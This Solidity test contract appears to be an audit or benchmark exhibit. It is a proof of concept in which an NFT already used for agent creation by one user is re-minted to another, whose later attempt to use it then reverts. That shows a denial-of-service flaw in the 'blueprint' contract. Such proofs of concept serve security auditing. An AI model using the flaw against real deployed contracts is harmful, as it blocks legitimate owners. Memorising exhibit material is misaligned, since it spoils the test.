// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC721.sol";

contract Exploit_434_L11_r1 is ExhibitHarness {
    MockERC721 nft;
    address alice = address(0xA11CE1);
    address bob = address(0xB0B);

    function exploit() internal override {
        _impact("token_decimals", 18);

        nft = new MockERC721();
        blueprint.setNFTContractAddress(address(nft));

        // Fresh NFT 456 owned by Bob (control), NFT 123 owned by Alice
        nft.mint(bob, 456);
        nft.mint(alice, 123);

        // Before probe: Bob legitimately uses a fresh NFT
        bytes memory dataBefore = abi.encodeWithSelector(
            blueprint.createAgentWithNFT.selector,
            bytes32(uint256(1)), "proposal", address(0), "url", uint256(456)
        );
        vm.prank(bob);
        bool okBefore = _probe("createAgentWithNFT", address(blueprint), dataBefore);
        assertTrue(okBefore, "before probe should succeed");

        // Alice uses NFT 123 for agent creation (sets Pickup), then transfers it to Bob
        vm.prank(alice);
        blueprint.createAgentWithNFT(bytes32(uint256(2)), "proposal", address(0), "url", 123);
        nft.mint(bob, 123); // transfer ownership to Bob

        // After probe: Bob now owns NFT 123 but cannot use it
        bytes memory dataAfter = abi.encodeWithSelector(
            blueprint.createAgentWithNFT.selector,
            bytes32(uint256(3)), "proposal", address(0), "url", uint256(123)
        );
        vm.prank(bob);
        bool okAfter = _probe("createAgentWithNFT", address(blueprint), dataAfter);
        assertFalse(okAfter, "after probe should revert");
    }
}
